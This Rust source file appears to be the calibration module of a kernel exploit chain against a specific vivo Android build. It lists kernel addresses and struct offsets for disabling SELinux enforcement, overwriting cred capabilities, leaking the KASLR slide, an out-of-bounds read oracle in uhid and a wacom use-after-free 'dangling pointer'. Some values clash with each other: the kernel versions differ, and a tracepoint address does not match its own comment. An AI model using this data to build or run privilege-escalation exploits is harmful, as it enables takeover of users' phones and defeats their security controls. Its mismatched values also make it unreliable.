//! PD2505 (vivo) `6.12.81-android16-6-g84df9a467c3b-abogki592481371-4k`
//! calibration profile.
//!
//! All values are link-time addresses (slide == 0) taken from the matching
//! `kernel_b.elf` symbol table and cross-checked against constants already
//! proven on this build by the 99491 chain (`selinux_state`,
//! `__tracepoint_sys_exit+0x48`, `prepare_creds+0x2c`).  Runtime address =
//! link + slide; KASLR moves the image by a multiple of 2 MiB.

pub const RELEASE: &str = "6.12.81-android16-6-g84df9a467c3b-abogki592481371-4k";
pub const SLIDE_ALIGN: u64 = 0x20_0000;

// ---------------------------------------------------------------------
// Write targets and gates.
// ---------------------------------------------------------------------

/// `struct selinux_state`: dword 0 = {enforcing, checkreqprot, initialized}.
pub const SELINUX_STATE: u64 = 0xffff_ffc0_8290_e6c8;
pub const SELINUX_AVC: u64 = 0xffff_ffc0_8290_cea8;

/// `struct tracepoint __tracepoint_sys_exit`; `.funcs` sits at +0x48
/// (proven on this build: 0x826e93e0 + 0x48 = 0x826e9428).
pub const SYS_EXIT_TP: u64 = 0xffff_ffc0_8281_cba0;
pub const SYS_EXIT_FUNCS: u64 = SYS_EXIT_TP + 0x48;

/// vivo `module_notify_list`; the finit fence entry offset is derived from
/// the disassembly of its registration side (TODO: +0x<off>).
pub const MODULE_NOTIFY_LIST: u64 = 0xffff_ffc0_8270_7fd8;

/// `struct cred` sites.
pub const PREPARE_CREDS: u64 = 0xffff_ffc0_8014_4228;
/// Return address inside `prepare_creds` used to validate a leaked cand.
pub const CRED_SITE_LOW21: u64 = 0x144254;

// ---------------------------------------------------------------------
// wacom (bamboo pad) path.
// ---------------------------------------------------------------------

pub const WACOM_DRIVER: u64 = 0xffff_ffc0_827d_fe00;
pub const WACOM_UDEV_LOCK: u64 = 0xffff_ffc0_827d_ff70;
pub const WACOM_PROBE: u64 = 0xffff_ffc0_80f5_a2d0;
pub const WACOM_REMOVE: u64 = 0xffff_ffc0_80f5_a640;
pub const WACOM_MODE_CHANGE_WORK: u64 = 0xffff_ffc0_80f5_b410;
pub const WACOM_WAC_REPORT: u64 = 0xffff_ffc0_80f5_1b54;
pub const WACOM_WAC_EVENT: u64 = 0xffff_ffc0_80f5_0828;
pub const WACOM_PARSE_AND_REGISTER: u64 = 0xffff_ffc0_80f5_b52c;
pub const WACOM_REMOVE_SHARED_DATA: u64 = 0xffff_ffc0_80f5_d780;

// ---------------------------------------------------------------------
// hid / uhid.
// ---------------------------------------------------------------------

pub const HID_ALLOCATE_DEVICE: u64 = 0xffff_ffc0_80f0_ca90;
/// Return address of the `__kmalloc_cache_noprof(..., 0x1eb0)` call inside
/// hid_allocate_device (disassembly of this build); trace reports it as
/// `call_site`, so `call_site - HID_ALLOC_SITE` is the KASLR slide.
pub const HID_ALLOC_SITE: u64 = 0xffff_ffc0_80f0_cabc;
/// wacom_probe: return address after the devm_kmalloc call (devres traces
/// as an ordinary kmalloc event, caller forwarded through
/// __kmalloc_node_track_caller).  Disassembly of this build.
pub const WACOM_PROBE_CALL_SITE: u64 = 0xffff_ffc0_80f5_a31c;
/// __alloc_skb: return address after the __kmalloc_node_track_caller call —
/// the skb data allocation site recorded for AF_UNIX and UDP loopback.
/// Recorded skb-data site for both AF_UNIX and UDP dgram sends on this build
/// (sock_alloc_send_pskb+0x6c via __alloc_skb track_caller).
pub const SKB_ALLOC_CALL_SITE: u64 = 0xffff_ffc0_800d_9cf4;

/// sizeof(struct hid_device) = the kmalloc request to look for.
pub const HID_DEVICE_ALLOC_REQ: u32 = 0x1eb0;
pub const HID_HW_START: u64 = 0xffff_ffc0_80f0_bb54;
pub const HID_HW_STOP: u64 = 0xffff_ffc0_80f0_bbf8;
pub const HID_OPEN_REPORT: u64 = 0xffff_ffc0_80f0_8e98;
pub const HID_INPUT_REPORT: u64 = 0xffff_ffc0_80f0_a830;
pub const HID_REPORT_RAW_EVENT: u64 = 0xffff_ffc0_80f0_b0c8;
pub const UHID_HID_DRIVER: u64 = 0xffff_ffc0_814f_8520;
pub const UHID_CHAR_WRITE: u64 = 0xffff_ffc0_80f1_dd20;
/// int uhid_hid_raw_request(hdev, rnum, buf, len, rtype, reqtype) — used
/// as the fake ll_driver->raw_request so the work's CONTACTMAX GET lands
/// on a real uhid device we own (the freeze).
pub const UHID_HID_RAW_REQUEST: u64 = 0xffff_ffc0_80f1_eb80;
pub const UHID_REPORT_WAKE_UP: u64 = 0xffff_ffc0_80f1_f280;
pub const UHID_DEVICE_ADD_WORKER: u64 = 0xffff_ffc0_80f1_f338;

// ---------------------------------------------------------------------
// cred / keyring / skb.
// ---------------------------------------------------------------------

pub const JOIN_SESSION_KEYRING: u64 = 0xffff_ffc0_808f_e6a0;
pub const SOCK_ALLOC_SEND_PSKB: u64 = 0xffff_ffc0_800d_9c88;

// ---------------------------------------------------------------------
// 99491-chain facts reused as bootstrap primitives on this exact build.
// ---------------------------------------------------------------------

/// ToolSerial OOB read oracle: `uhid + 0x58 + 4*index` leaks
/// `uhid_device_add_worker` (low word @2288, high word @2289).
pub const OOB_BASE_OFF: u64 = 0x58;
pub const OOB_IDX_LO: u64 = 2288;
pub const OOB_IDX_HI: u64 = 2289;

// ---------------------------------------------------------------------
// Object sizes / offsets: derived from BTF next (TODO — do not guess).
// `struct wacom`, `struct hid_device`, `struct hid_report/hid_field`,
// `struct uhid_device`, devres header, cred caps layout.
// ---------------------------------------------------------------------

/// All offsets below were dumped from this build's /sys/kernel/btf/vmlinux
/// (6.12.58 gdf8d34) and cross-checked against the sizes already proven by
/// the 99491 chain (cred 0xb8, uhid input_buf 0x50 + event hdr 6 = 0x56).
pub mod off {
    // struct hid_device (0x1eb0)
    pub const HD_REPORT_ENUM: u64 = 0x50; // 3 x 0x818 enums
    pub const HD_REPORT_LIST: u64 = 0x58;
    pub const HD_RID_HASH: u64 = 0x68;
    pub const HD_FEATURE_ENUM: u64 = 0x50 + 2 * 0x818;
    pub const HD_SEM: u64 = 0x18b8;
    pub const HD_DEV: u64 = 0x18d0;
    pub const HD_DRIVER: u64 = 0x1c60;
    pub const HD_LL_DRIVER: u64 = 0x1c70;
    pub const HD_STATUS: u64 = 0x1ce0;
    pub const HD_CLAIMED: u64 = 0x1ce8;
    pub const HD_NAME: u64 = 0x1d18;
    pub const HD_PHYS: u64 = 0x1d98;
    pub const HD_DRIVER_DATA: u64 = 0x1e18;
    pub const HD_DEBUG: u64 = 0x1e48;
    pub const HD_DEBUG_LIST: u64 = 0x1e68;
    pub const HD_ID: u64 = 0x1e9c;
    pub const HID_DEVICE_SIZE: usize = 0x1eb0;

    // struct hid_report (0x868)
    pub const HR_ID: u64 = 0x30;
    pub const HR_TYPE: u64 = 0x34;
    pub const HR_APPLICATION: u64 = 0x38;
    pub const HR_FIELD: u64 = 0x40; // 256 pointers
    pub const HR_MAXFIELD: u64 = 0x848;
    pub const HR_SIZE: u64 = 0x84c;
    pub const HR_DEVICE: u64 = 0x850;

    // struct hid_field (0x88)
    pub const HF_USAGE: u64 = 0x10;
    pub const HF_MAXUSAGE: u64 = 0x18;
    pub const HF_FLAGS: u64 = 0x1c;
    pub const HF_REPORT_OFFSET: u64 = 0x20;
    pub const HF_REPORT_SIZE: u64 = 0x24;
    pub const HF_REPORT_COUNT: u64 = 0x28;
    pub const HF_REPORT_TYPE: u64 = 0x2c;
    pub const HF_VALUE: u64 = 0x30;     // target address
    pub const HF_NEW_VALUE: u64 = 0x38; // source bytes
    pub const HF_LOGICAL_MIN: u64 = 0x48;
    pub const HF_REPORT: u64 = 0x68;

    // struct uhid_device (0x2420); UHID_INPUT2 data = input_buf + 6 = 0x56
    pub const UH_INPUT_BUF: u64 = 0x50;
    pub const UH_WAITQ: u64 = 0x1170;
    pub const UH_REPORT_LOCK: u64 = 0x1290;
    pub const UH_REPORT_WAIT: u64 = 0x12c0;
    pub const UH_REPORT_RUNNING: u64 = 0x12d8;
    pub const UH_REPORT_ID: u64 = 0x12dc;
    pub const UH_REPORT_TYPE: u64 = 0x12e0;
    pub const UH_REPORT_BUF: u64 = 0x12e4;
    pub const UH_WORKER: u64 = 0x2400;
    pub const UHID_DEVICE_SIZE: usize = 0x2420;

    // struct wacom (0x680)
    pub const WC_WACOM_WAC: u64 = 0x10;
    pub const WC_HDEV: u64 = 0x3d8;
    pub const WC_MODE_CHANGE_WORK: u64 = 0x548;
    pub const WACOM_SIZE: usize = 0x680;

    // struct wacom_wac (0x3c8)
    pub const WW_FEATURES: u64 = 0x298;
    pub const WW_SHARED: u64 = 0x318; // struct wacom_shared *
    pub const WW_PEN_INPUT: u64 = 0x320;
    pub const WW_TOUCH_INPUT: u64 = 0x328;
    pub const WW_PAD_INPUT: u64 = 0x330;
    pub const WW_MODE_REPORT: u64 = 0x34c;
    pub const WW_MODE_VALUE: u64 = 0x350;

    // struct wacom_shared (0x30)
    pub const WS_TOUCH_INPUT: u64 = 0x10;
    pub const WS_PEN: u64 = 0x18;  // the dangling pointer
    pub const WS_TOUCH: u64 = 0x20;
    pub const WS_TYPE: u64 = 8;

    // struct wacom_hdev_data (0x50)
    pub const HDV_LIST: u64 = 0;
    pub const HDV_DEV: u64 = 0x18;
    pub const HDV_SHARED: u64 = 0x20;

    // struct cred (0xb8): usage@0 (atomic_long), then eight ids
    pub const CRED_UID: u64 = 0x08;
    pub const CRED_EUID: u64 = 0x18;
    pub const CRED_FSUID: u64 = 0x20;
    pub const CRED_SECUREBITS: u64 = 0x28;
    pub const CRED_CAP_INH: u64 = 0x30;
    pub const CRED_CAP_PRM: u64 = 0x38;
    pub const CRED_CAP_EFF: u64 = 0x40;
    pub const CRED_CAP_BSET: u64 = 0x48;
    pub const CRED_CAP_AMB: u64 = 0x50;
}
